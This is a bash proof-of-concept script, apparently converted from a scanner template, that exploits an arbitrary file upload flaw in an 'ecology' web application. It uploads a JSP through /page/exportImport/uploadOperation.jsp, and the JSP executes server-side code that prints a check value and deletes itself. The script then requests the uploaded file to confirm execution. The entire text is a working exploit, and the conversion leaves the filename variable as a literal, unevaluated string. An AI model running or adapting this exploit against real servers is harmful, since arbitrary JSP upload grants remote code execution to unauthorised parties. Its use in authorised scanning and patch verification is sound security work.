#!/bin/bash
# Converted from pocs\ecology-arbitrary-file-upload.yml

r1="randomLowercase(4)"
r2=$(( $RANDOM % (44800 - 40000) + 40000 ))
r3=$(( $RANDOM % (44800 - 40000) + 40000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/page/exportImport/uploadOperation.jsp" "Content-Type:multipart/form-data; boundary=b0d829daa06c13d6b3e16b0ad21d1eed" "--b0d829daa06c13d6b3e16b0ad21d1eed
Content-Disposition: form-data; name=\"file\"; filename=\"$r1.jsp\"
Content-Type: application/octet-stream

<%out.print($r2 * $r3);new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
--b0d829daa06c13d6b3e16b0ad21d1eed--
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/page/exportImport/fileTransfer/$r1.jsp"
